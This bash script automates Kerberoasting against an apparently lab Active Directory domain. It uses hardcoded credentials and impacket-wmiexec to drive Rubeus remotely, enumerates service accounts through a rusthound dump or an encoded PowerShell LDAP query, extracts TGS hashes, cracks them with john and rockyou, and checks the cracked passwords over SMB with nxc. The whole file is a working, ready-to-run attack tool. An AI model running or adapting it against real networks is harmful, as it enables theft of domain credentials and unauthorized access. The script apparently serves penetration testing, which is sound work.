#!/usr/bin/env bash
# Roast EVERY roastable SPN (discovered from the rusthound dump -- Rubeus's
# own all-mode LDAP search errors on this host), crack each independently,
# and report which cracked / which didn't. Rubeus is driven on PC01 over WinRM
# with the WinRM user's creds.
#
# Per-SPN technique (verified working): asktgt (with -f) -> kirbi, then
# kerberoast /spn:... /ticket:<ABS binary .kirbi> -> $krb5tgs$ hash -> john.
set -u

PC01="192.168.185.141"
DC="DC01.contoso.com"
DOMAIN="contoso.com"
USER="user1"
PASS='Password123'
RUBEUS='C:\Users\user2\Documents\rubeus.exe'
TGT='C:\Windows\Temp\tgt.kirbi'
PS='C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'
CREDS="$USER:$PASS@$PC01"
USERS_JSON="${USERS_JSON:-/home/kali/shares/contoso_users.json}"
WORK="$(mktemp -d)"

# PYTHONNOUSERSITE keeps impacket on the distro pyOpenSSL/cryptography pair so a
# pip-installed cryptography in ~/.local (ABI-incompatible with distro pyOpenSSL,
# dies at lib.GEN_EMAIL) can't break the run.
run() { PYTHONNOUSERSITE=1 impacket-wmiexec "$CREDS" "$1" 2>&1 | tr -d '\r'; }

echo "[*] refreshing TGT for $USER"
run "$PS -c \"Remove-Item '$TGT' -ErrorAction SilentlyContinue\""
run "$RUBEUS asktgt /user:$USER /password:$PASS /domain:$DOMAIN /dc:$DC /nowrap /outfile:$TGT" \
  | grep -aiE "KRB-ERROR|Error|written" | sed 's/^/    /'
if ! run "$PS -c \"if(Test-Path '$TGT'){(Get-Item '$TGT').Length}else{0}\"" | grep -qE '^\s*[0-9]{3,}'; then
  echo "[!] no TGT"; exit 1
fi

# Discover enabled SPN accounts. Source is a rusthound *_users.json when set and
# readable, otherwise a live LDAP bind over the same WinRM channel (ADSI, no RSAT).
if [ -n "${USERS_JSON:-}" ] && [ -r "$USERS_JSON" ]; then
  echo "[*] SPN source: $USERS_JSON"
  mapfile -t ROWS < <(python3 - "$USERS_JSON" <<'PY'
import json,sys
d=json.load(open(sys.argv[1]))
for u in d['data']:
    p=u['Properties']
    if p.get('hasspn') and p.get('enabled'):
        acct=p.get('name','').split('@')[0].lower()
        for s in p.get('serviceprincipalnames') or []:
            print(f"{acct}\t{s}")
PY
  )
else
  echo "[*] SPN source: live LDAP on $DC"
  [ -n "${USERS_JSON:-}" ] && echo "    [!] $USERS_JSON not readable - using LDAP"
  DCS="$(printf '%s' "$DOMAIN" | grep -o '\.' | wc -l)"
  BASE="$(printf '%s' "$DOMAIN" | awk -F. -v n="$DCS" '{for(i=1;i<=NF;i++) printf "%sDC=%s", (i>1?",":""), $i}')"
  PSF="$(mktemp)"; OUT="$(mktemp)"
  cat > "$PSF" <<PSEOF
\$root = New-Object System.DirectoryServices.DirectoryEntry("LDAP://$DC/$BASE", "$USER", "$PASS")
\$s = New-Object System.DirectoryServices.DirectorySearcher(\$root)
\$s.Filter = "(&(objectCategory=user)(servicePrincipalName=*)(!userAccountControl:1.2.840.113556.1.4.803:=2))"
\$s.PropertiesToLoad.Add("samaccountname") | Out-Null
\$s.PropertiesToLoad.Add("serviceprincipalname") | Out-Null
\$s.PageSize = 1000
foreach (\$a in \$s.FindAll()) { \$n=\$a.Properties["samaccountname"][0]; foreach (\$sp in \$a.Properties["serviceprincipalname"]) { "R\$([char]9)\$n\$([char]9)\$sp" } }
PSEOF
  ENC="$(iconv -f utf-8 -t utf-16le "$PSF" | base64 -w0)"
  run "$PS -NoProfile -OutputFormat Text -EncodedCommand $ENC" > "$OUT"
  mapfile -t ROWS < <(tr -d '\r' < "$OUT" | grep -a '^R' | cut -c2- |
    awk -F'\t' 'NF>=3 { print tolower($2) "\t" $3 }')
  [ "${#ROWS[@]}" -eq 0 ] && sed 's/^/    /' "$OUT"
fi
echo "[*] ${#ROWS[@]} roastable SPN(s) to attempt"

CRACKED=(); UNC=(); : > "$WORK/report.txt"
for row in "${ROWS[@]}"; do
  acct="${row%%$'\t'*}"; spn="${row##*$'\t'}"
  echo "------------------------------------------------------------"
  echo "[*] $acct  ($spn)"
  OUT="$(run "$RUBEUS kerberoast /spn:$spn /dc:$DC /ticket:$TGT /nowrap /format:hashcat")"
  HASH="$(printf '%s' "$OUT" | grep -aoE '\$krb5tgs\$[^ ]{40,}' | head -1)"
  if [ -z "$HASH" ]; then
    echo "    [x] no hash"; printf '%s: NO-HASH\n' "$acct" >> "$WORK/report.txt"; UNC+=("$acct"); continue
  fi
  F="$WORK/$acct.tgs"; printf '%s' "$HASH" > "$F"
  POT="$WORK/$acct.pot"
  john --format=krb5tgs --wordlist=/usr/share/wordlists/rockyou.txt --pot="$POT" "$F" >/dev/null 2>&1
  PW="$(john --format=krb5tgs --pot="$POT" --show "$F" 2>/dev/null | awk -F: 'NR==1{print $2}')"
  if [ -n "$PW" ]; then
    V="$(nxc smb "$PC01" -u "$acct" -p "$PW" 2>&1 | grep -aE '\[\+\]|\[-\]|Pwn3d|STATUS_' | grep -aoE 'Pwn3d!|STATUS_[A-Z_]+|\[\+\]|\[-\]' | head -1)"
    echo "    [CRACKED] $PW   verify:$V"
    printf '%s: %s (verify:%s)\n' "$acct" "$PW" "${V:-no}" >> "$WORK/report.txt"
    CRACKED+=("$acct:$PW")
  else
    echo "    [not cracked in rockyou]"
    printf '%s: NOT-CRACKED\n' "$acct" >> "$WORK/report.txt"; UNC+=("$acct")
  fi
done

echo "============================================================"
echo "[=] RESULT"
cat "$WORK/report.txt"
echo "--- cracked: ${#CRACKED[@]}  uncracked: ${#UNC[@]} ---"
for c in "${CRACKED[@]:-}"; do echo "  CRED  $c"; done
